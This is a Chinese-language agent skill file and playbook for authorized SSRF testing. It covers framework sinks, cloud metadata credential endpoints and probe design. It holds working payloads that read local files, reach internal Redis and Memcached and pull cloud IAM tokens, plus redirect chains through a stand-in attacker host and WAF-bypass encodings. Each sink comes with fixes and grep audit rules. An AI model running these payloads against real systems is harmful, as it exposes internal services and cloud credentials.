---
name: redteam-ssrf
description: "SSRF 服务端请求伪造测试 — 基础/盲 SSRF、协议走私、中外云元数据（AWS/GCP/Azure/阿里/腾讯）、Flask/Django/DRF/Next.js 框架级 sink 表、探测载荷四模块、白盒 grep 清单。Use when 授权测试中验证服务端可控 URL 请求、云元数据泄露或白盒定位 SSRF sink；不含 XXE/CSRF/防御侧审计。"
version: 1.1.0
author: Hermes Agent (inspired by VulnClaw redteam-ssrf-detail-pack; v1.1.0 框架 sink 库来自 <gap-id>)
license: MIT
metadata:
  hermes:
    unattended: confirm
    tags: [ssrf, server-side-request-forgery, cloud-metadata, protocol-smuggling, framework-sinks, imdsv2, flask, django, drf, nextjs, sast-grep]
---

# SSRF 服务端请求伪造测试

> **版本**: v1.1.0（2026-12-02，<gap-id> / <card-id>）。v1.0.0 通用流程保留；本版新增框架级 sink 表、中外云元数据端点补全、探测载荷四模块、白盒 grep 清单。
> **来源**: 触发源为 FreeBuf《SSRF 漏洞的跨框架利用：从 Flask 到 Next.js》（2026-11-12，二手转述）。全部框架断言已对官方文档/OWASP 复核；仅原文实验数字保留「原文实验值、未独立复现」标注。
> **markings**: TLP:GREEN/CLEAR
> **占位符**: TARGET=授权测试目标；ATTACKER-BOX=测试方自控的回调/重定向主机。所有载荷仅限授权环境执行。
> **证据标签**: [官方]=厂商官方文档（随文附 URL）；[OWASP]=OWASP SSRF Prevention Cheat Sheet；[原文]=FreeBuf 原文转述或实验值，未独立复现；[社区]=社区资料（PayloadsAllTheThings）。复核 2026-12-02 初版；2026-12-22 收口复验 13 个断言域全绿（9 项缓存命中、4 项新鲜核验、requests 双通道），存档于 hack-exploit profile cache/web/。

## 触发条件 / When to Use

- 授权测试中发现「服务端按用户输入的 URL 发请求」的功能：webhook、图片/导入代理、预览抓取、回调。
- 白盒审计前先跑 grep 清单（见文末）定位 sink 候选，再逐个验证。
- 云上目标验证元数据可达性，判定 IMDSv2 / 阿里云安全加固模式是否生效。
- 不适用：XXE 触发的 SSRF（走 XXE 流程）、CSRF、纯前端 URL 校验问题。

## 漏洞原理

SSRF 允许攻击者诱导服务器向任意目标发起请求，绕过网络边界访问内部资源。[OWASP] 三类高发入口：用户提交图片/头像 URL 由应用下载、用户自定义 webhook/回调 URL、应用间内部服务调用。首跳请求通常是 HTTP。后端 URL 库可能跟进 `file://`、`phar://`、`gopher://`、`data://`、`dict://` 等协议。

## 通用检测方法

### 手动检测
```bash
# 基础检测
curl -s "https://TARGET/api/fetch?url=http://127.0.0.1:22"
curl -s "https://TARGET/api/fetch?url=http://169.254.169.254/latest/meta-data/"

# DNS 重绑定检测
curl -s "https://TARGET/api/fetch?url=http://attacker-controlled-domain.com"

# 协议走私（后端库支持时）
curl -s "https://TARGET/api/fetch?url=gopher://127.0.0.1:6379/_INFO"
curl -s "https://TARGET/api/fetch?url=dict://127.0.0.1:11211/stats"
curl -s "https://TARGET/api/fetch?url=file:///etc/passwd"
```

## 框架级 sink 表（v1.1.0 新增）

| # | 框架/库 | 危险写法 | 核心机制 |
|---|---|---|---|
| S1 | Flask + requests | `requests.get(request.args['url'])` 未设 allow_redirects | 默认跟随重定向最多 30 跳，末跳目标不受初始校验 |
| S2 | Flask + Pillow | `Image.open(urlopen(user_url))` | urllib 官方支持 file/ftp/data 协议，`file://` 直达 |
| S3 | Django | `HttpResponseRedirect(user_input)` | 构造函数接受完整外部 URL，未校验即开放重定向 |
| S4 | DRF + 应用层 | `HyperlinkedIdentityField` + 租户可控基址 | 服务端按用户可控基址回源请求 |
| S5 | Next.js | `getServerSideProps` 内 `fetch(query.image)` | 服务端隐式信任客户端可控 URL |
| S6 | Next.js | `<Image src={userInput}>` 宽配 `remotePatterns` | 优化器服务端代抓远程图，重定向不重校验 |

### S1 Flask + requests：默认跟随重定向

危险写法：

```python
@app.route("/fetch")
def fetch():
    return requests.get(request.args["url"]).text
```

为何危险：[官方] requests 的 `allow_redirects` 默认 True（https://requests.readthedocs.io/en/latest/api/）。`Session.max_redirects` 默认 `DEFAULT_REDIRECT_LIMIT`，即 30 跳。只校验首跳 URL 时，30x 链的末跳目标不受校验。[OWASP] 明确建议：禁用客户端跟随重定向，防止输入校验被绕过。

验证载荷（授权环境）：

```bash
# ATTACKER-BOX 上放一个 302：/logo -> http://169.254.169.254/latest/meta-data/
curl -s "https://TARGET/fetch?url=http://ATTACKER-BOX/logo"
# 盲打：末跳指向 OOB DNS 唯一子域
curl -s "https://TARGET/fetch?url=http://ATTACKER-BOX/redir?to=http://token1.oob.example/"
```

修复：`allow_redirects=False`；需要跳转时手动逐跳取 `Location`、重新解析并校验 IP 后再请求；或事后校验 `r.history` 全链路。

### S2 Flask + Pillow：远程图片下载

危险写法：

```python
img = Image.open(urlopen(request.args["image"]))            # 变体 A
img = Image.open(io.BytesIO(requests.get(url).content))     # 变体 B
```

为何危险：[官方] Pillow 教程本身演示 `Image.open(urlopen(url))` 与 `Image.open(io.BytesIO(...))`；`Image.open` 的 fp 接受任何实现 read/seek/tell 的二进制文件对象（https://pillow.readthedocs.io/en/stable/reference/Image.html）。[官方] `urllib.request` 支持的协议清单为 HTTP、FTP、本地文件、data URL（https://docs.python.org/3/library/urllib.request.html）——变体 A 下 `file:///etc/passwd`、`ftp://`、`data:` 直达。变体 B 限 http(s)，但常见写法不传 timeout，慢响应成为端口探测侧信道。[OWASP] 与 [官方] 阿里云文档均把「下载用户提供的图片 URL」列为 SSRF 顶级入口。[原文] 称 gopher 可传入此链路：requests/urllib 均无原生 gopher 支持，未独立复现，按协议走私单独评估。

验证载荷（授权环境）：

```bash
curl -s "https://TARGET/avatar?image=file:///etc/hostname"        # 变体 A
curl -s "https://TARGET/avatar?image=http://169.254.169.254/latest/meta-data/"  # 变体 B
```

修复：校验 scheme+host 白名单；变体 A 禁用 urlopen；显式传 timeout；限 Content-Length 与 `Image.MAX_IMAGE_PIXELS`（[官方] Pillow 解压炸弹保护，默认触发 DecompressionBombWarning）。

### S3 Django：HttpResponseRedirect

危险写法：

```python
return HttpResponseRedirect(request.GET["next"])
```

为何危险：[官方] HttpResponseRedirect 第一参数可为完整外部 URL（fully qualified URL，https://docs.djangoproject.com/en/stable/ref/request-response/）——未校验即开放重定向。[官方] 同文档：HTTP 头字段不得含 CR/LF，含换行会抛 BadHeaderError——现代 Django 默认路径上 CRLF 响应分裂被框架拦截。[原文] 称 Django 4.2 + Gunicorn + Nginx 下 CRLF 注入→响应分裂→反代转 SSRF 成功率 68%：原文实验值、未独立复现；与 BadHeaderError 现状存在张力，仅在旧版本或自拼响应头的路径上可能成立。

验证载荷（授权环境）：

```bash
curl -sI "https://TARGET/login?next=https://example.org/"           # 开放重定向本体
curl -sI "https://TARGET/login?next=%0d%0aInjected:%20true"        # CRLF：观察 500/BadHeaderError
```

修复：`django.utils.http.url_has_allowed_host_and_scheme(url, allowed_hosts={request.get_host()})`（Django 3.0 起由 is_safe_url 更名）；只接受站内相对路径更稳。

### S4 DRF：HyperlinkedIdentityField + 用户可控基址

危险写法（应用层组合）：

```python
class TenantObjectSerializer(serializers.HyperlinkedModelSerializer):
    class Meta:
        model = TenantObject
        fields = ["url", ...]
# 服务端另按「租户配置的 EXTERNAL_API_BASE_URL」发起回源请求
```

为何危险：[官方] DRF 的 `HyperlinkedIdentityField` 是只读 identity 字段（"This field is always read-only"，https://www.django-rest-framework.org/api-guide/relations/）——字段本身只做 URL 序列化，不发请求。SSRF 风险在应用层组合：链接基址由租户/用户可控（env、数据库字段），服务端按该基址回源。[OWASP] Case：用户可提供外部 URL 的系统须默认拒绝。多租户 SaaS 场景为 [原文] 转述，未独立复现。

验证载荷（授权环境）：

```bash
# 租户面板把基址改为元数据地址，再触发任意「按链接回源」功能（webhook/预览/头像导入）
# 基址 http://169.254.169.254/ + 触发回源 + OOB DNS 观察出网
```

修复：基址白名单（协议+主机+端口），租户只能改路径；出站统一走 egress 代理。

### S5 Next.js：getServerSideProps 内 fetch

危险写法：

```javascript
export async function getServerSideProps({ query }) {
  const res = await fetch(query.image);   // query 来自查询串，客户端可控
  ...
}
```

为何危险：[官方] getServerSideProps 在每次请求时于服务端执行，可直接写服务端代码（含 fetch）；`query` 即查询串（https://nextjs.org/docs/pages/api-reference/functions/get-server-side-props）。[MDN] fetch 的 `redirect` 默认 `follow`（https://developer.mozilla.org/en-US/docs/Web/API/RequestInit）——首跳校验同样被重定向绕过。

验证载荷（授权环境）：

```bash
curl -s "https://TARGET/page?image=http://127.0.0.1:3000/"
curl -s "https://TARGET/page?image=http://ATTACKER-BOX/redir"   # 302 进内网
```

修复：query 参数只收 id/slug 并映射白名单，不透传完整 URL；必须发请求时先解析 DNS 并校验 IP 非私网/链路本地段。

### S6 Next.js：Image 优化器代理抓取

危险写法：

```jsx
<Image src={userInputUrl} />   // remotePatterns 宽配（通配 hostname）/旧版 domains/自定义 loader
```

为何危险：[官方] 外链 src 必须配置 `remotePatterns`，否则返回 400（https://nextjs.org/docs/app/api-reference/components/image）；Image Optimization API 由服务端代为抓取远程图（默认 loader 不转发鉴权头）。[官方] 同文档 `maximumRedirects`：默认跟随重定向最多 3 次，且「重定向目标无需满足 remotePatterns」——放行域 302 即可进入内网/元数据。[官方] `dangerouslyAllowLocalIP` 默认 false（v16 起新增该拦截），官方自述启用该配置会带来 SSRF 风险；v16 之前的版本没有本地 IP 拦截。`unoptimized`、自定义 loader、已废弃的 `domains` 是绕过优化器校验的旁路。

验证载荷（授权环境）：

```bash
# 放行域上放 /logo.png 302 -> http://169.254.169.254/latest/meta-data/
curl -s "https://TARGET/_next/image?url=http%3A%2F%2FATTACKER-BOX%2Flogo.png&w=64&q=75"
```

修复：`remotePatterns` 收紧到协议+主机+路径+search；`images.maximumRedirects: 0`；v16 保持 `dangerouslyAllowLocalIP: false`；SVG 用 `unoptimized` 且不收外链。

## 云元数据端点（v1.1.0 补全）

| 云 | 端点 | 认证要求 | 高价值回显字段 |
|---|---|---|---|
| AWS IMDSv1 | `169.254.169.254/latest/meta-data/`（IPv6 `fd00:ec2::254`） | 无 | `iam/security-credentials/<role>`、`instance-id` |
| AWS IMDSv2 | 同上 | PUT `/latest/api/token`（`X-aws-ec2-metadata-token-ttl-seconds`）取 token，后续请求带 `X-aws-ec2-metadata-token` | 同上 |
| AWS 容器 | `169.254.170.2`（ECS task）/ `169.254.170.23`（EKS Pod Identity） | 任务角色 | 容器凭证 JSON |
| GCP | `metadata.google.internal/computeMetadata/v1`（推荐域名；`169.254.169.254`；IPv6 `fd20:ce::254`） | 必须 `Metadata-Flavor: Google` 头，否则拒答；带 `X-Forwarded-For` 的请求直接拒 | `instance/hostname`、`instance/service-accounts/default/token` |
| Azure | `169.254.169.254/metadata/instance?api-version=YYYY-MM-DD` | 必须 `Metadata: true` 头 + api-version | `compute/name`、`identity/oauth2/token` |
| 阿里云 | `100.100.100.200/latest/meta-data/` | 普通模式直接 GET；安全加固模式需 PUT `/latest/api/token`（`X-aliyun-ecs-metadata-token-ttl-seconds`）取 token，后续带 `X-aliyun-ecs-metadata-token`，无 token 返回 403 | `instance-id`、`ram/security-credentials/` |
| 腾讯云 | `metadata.tencentyun.com/latest/meta-data/` | 官方文档未要求头 | `instance-id`、`cam/security-credentials/<role>`（临时凭证，文档标注有效期 12 小时） |
| 腾讯云别名 | `169.254.169.254/latest/meta-data/` | — | [社区] PayloadsAllTheThings 记载；腾讯官方文档只用域名，未独立复现 |

来源：[官方] https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-v2-how-it-works.html（IMDSv2 可配置强制，官方定位为对 SSRF 的纵深防御）；[官方] https://docs.cloud.google.com/compute/docs/metadata/querying-metadata；[官方] https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service；[官方] https://www.alibabacloud.com/help/en/ecs/user-guide/view-instance-metadata（该文档自身把「下载外链图片」列为 SSRF 入口示例）；[官方] https://cloud.tencent.com/document/product/213/4934；[OWASP] deny-list 表另收 `169.254.170.2`/`169.254.170.23` 与 `fd00:ec2::254`。

IMDSv2 探测（授权环境，先取 token 再对比）：

```bash
# 经 SSRF 入口若可控请求方法与头部：
curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"
curl "http://169.254.169.254/latest/meta-data/" -H "X-aws-ec2-metadata-token: <TOKEN>"
# 无 token 的 GET 被拒（401/404 视实例配置）→ IMDSv2 强制生效；两者都成功 → v1 仍开放
```

阿里云安全加固模式同型：PUT `/latest/api/token` → `X-aliyun-ecs-metadata-token`；无 token 为 403（[官方] 阿里云 ECS 文档）。

注意：GCP/Azure 需要专用头，而多数 SSRF 入口只能注入 URL 不能注入头——「无头被拒」这一事实本身证明请求到达了元数据服务，即 SSRF 成立的证据；能否取到内容取决于头部注入能力。

## 探测载荷设计四模块（v1.1.0 新增）

### 模块一：URL 解析器差异

[OWASP] deny-list 建议 + 解析器分歧处理（「把解析器分歧当拒绝处理」）：

- 十六进制：`http://0x7f000001/`；Dword 十进制：`http://2130706433/`；八进制：`http://0177.0.0.1/`
- 短格式：`http://127.1/`；IPv6 映射：`http://[::ffff:127.0.0.1]/`；NAT64：`64:ff9b::/96` 前缀包 IPv4
- 编码：`%31%32%37%2e%30%2e%30%2e%31`、双重编码 `%2531...`
- userinfo 混淆：`http://127.0.0.1@ATTACKER-BOX/`（WHATWG 与 RFC 3986 解析不一致）
- DNS 重绑定多轮解析对比：校验时解析公网 IP、服务端实际请求时解析内网 IP。用多轮 `dig A` 对比同一域名的记录变化；[OWASP] DNS pinning 章节建议 A/AAAA 双记录解析后按 IP 校验

### 模块二：定时端口探测

判据（本卡未实测，判据为方法论设计；TCP 三态为标准行为）：

- closed：RST 快速返回 → 应用报「连接拒绝」类错误，耗时短
- open 且协议握手前静默（Redis 6379、Mongo 27017、MySQL 3306）：连接建立后无数据 → 挂起/超时
- filtered：防火墙静默丢弃 → 一致的长超时，与 open 需靠多次采样方差区分

盲打时每次探测用 OOB DNS 唯一子域标记（`port6379.token.oob.example`），按回显排序推断端口状态。服务端库支持时用 `gopher://`/`dict://` 直接发协议交互载荷（见通用检测方法）。

### 模块三：元数据回显判定

三层判定，逐层递进：

1. 连接成功：到达元数据服务但被拒（IMDSv2 无 token 401、阿里加固 403、GCP 缺头拒答、Azure 缺头 400）——SSRF 本身已成立
2. 内容返回：200 + 上表「高价值回显字段」——元数据泄露成立，取凭证即高危
3. 错误差异：DNS 失败/连接拒绝/超时的报错文案不同——用于盲打区分目标状态

时间与响应大小侧信道适用于只透传部分错误的应用。

### 模块四：WAF 绕过

- 重定向链：3-5 跳 302，每跳换域、换 IP 格式，末跳进内网。[官方] requests 默认跟随 30 跳；[官方] Next.js 优化器跟随 3 跳且不重校验 remotePatterns
- IP 格式变换：`127.0.0.1` → `127.1` / `0x7f000001` / `2130706433` / 八进制 / 编码
- 域名解析：`localtest.me` / `nip.io` / `sslip.io`（解析到 127.0.0.1 的公共域）
- 协议替换：http → `dict://` / `gopher://` / `file://`（后端库支持时）
- IPv4→IPv6：`[::ffff:127.0.0.1]`、NAT64 前缀
- URL 编码：`%31%32%37%2e%30%2e%30%2e%31`、双重编码

## 修复建议

1. 白名单允许的协议、主机、端口；校验「解析后的 IP」而非域名
2. 禁止内网/链路本地段：`127.0.0.0/8`、`169.254.0.0/16`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`fd00::/8`、IPv4 映射 IPv6 与 NAT64 归一化后再比对
3. 禁止跟随重定向，或逐跳重校验：requests `allow_redirects=False`；Next.js `images.maximumRedirects: 0`
4. 使用专用 egress 代理，出口处再做一次 IP 黑名单
5. 元数据加固：AWS 强制 IMDSv2；阿里云切安全加固模式；GCP/Azure 头部要求为默认
6. 框架级：Django 用 `url_has_allowed_host_and_scheme` 校验 next；Pillow 链路禁 urlopen、传 timeout、限大小；Next.js 收紧 remotePatterns

## 白盒审计 grep 清单（v1.1.0 新增，供 SAST / hack-auditor 直接落规则）

```bash
# Python 侧
rg -n --type py 'requests\.(get|post)\([^)]*request\.(args|form|json|GET|POST)'   # S1 sink：用户输入直入请求
rg -n --type py 'allow_redirects\s*=\s*True'                                      # S1：显式开启重定向
rg -n --type py 'Image\.open\('                                                   # S2：需伴随 requests/urlopen 复核
rg -n --type py 'urlopen\('                                                       # S2 变体 A：file/ftp/data 直达
rg -n --type py 'HttpResponseRedirect\('                                          # S3：检查入参是否经校验
rg -n --type py 'HyperlinkedIdentityField'                                        # S4：追查基址来源是否租户可控

# JS/TS 侧
rg -n -g '*.{js,jsx,ts,tsx}' 'getServerSideProps'                                 # S5：检查函数体内 fetch 的入参来源
rg -n -g '*.{js,jsx,ts,tsx}' 'fetch\((query|params)\.'                            # S5 sink：query/params 直入 fetch
rg -n -g '*.tsx' '<Image[^>]+src=\{'                                              # S6：追查 src 是否用户输入
```

误报控制：`Image.open` 单独命中噪音大，须伴随 `requests|urlopen|http` 行复核。S1 首条命令只覆盖「参数直接来自 request.*」的写法；中间变量需人工追踪或用 Semgrep 数据流分析（[OWASP] 推荐 semgrep.dev/r?q=ssrf 规则集）。

## 参考资源

- OWASP SSRF Prevention Cheat Sheet：https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
- requests API（allow_redirects 默认 / max_redirects=30）：https://requests.readthedocs.io/en/latest/api/
- Python urllib.request（支持协议清单）：https://docs.python.org/3/library/urllib.request.html
- Pillow Image / 教程：https://pillow.readthedocs.io/en/stable/reference/Image.html
- Django request/response（HttpResponseRedirect / BadHeaderError）：https://docs.djangoproject.com/en/stable/ref/request-response/
- DRF relations（HyperlinkedIdentityField）：https://www.django-rest-framework.org/api-guide/relations/
- Next.js Image 组件（remotePatterns / maximumRedirects / dangerouslyAllowLocalIP）：https://nextjs.org/docs/app/api-reference/components/image
- Next.js getServerSideProps：https://nextjs.org/docs/pages/api-reference/functions/get-server-side-props
- AWS IMDSv2：https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-v2-how-it-works.html
- GCP 元数据（Metadata-Flavor）：https://docs.cloud.google.com/compute/docs/metadata/querying-metadata
- Azure IMDS：https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service
- 阿里云 ECS 元数据：https://www.alibabacloud.com/help/en/ecs/user-guide/view-instance-metadata
- 腾讯云 CVM 元数据：https://cloud.tencent.com/document/product/213/4934
- MDN RequestInit（fetch redirect 默认 follow）：https://developer.mozilla.org/en-US/docs/Web/API/RequestInit
- PayloadsAllTheThings SSRF：https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SSRF%20Injections
- 触发源（二手转述，未独立复现项已在文中标注）：FreeBuf《SSRF 漏洞的跨框架利用：从 Flask 到 Next.js》2026-11-12
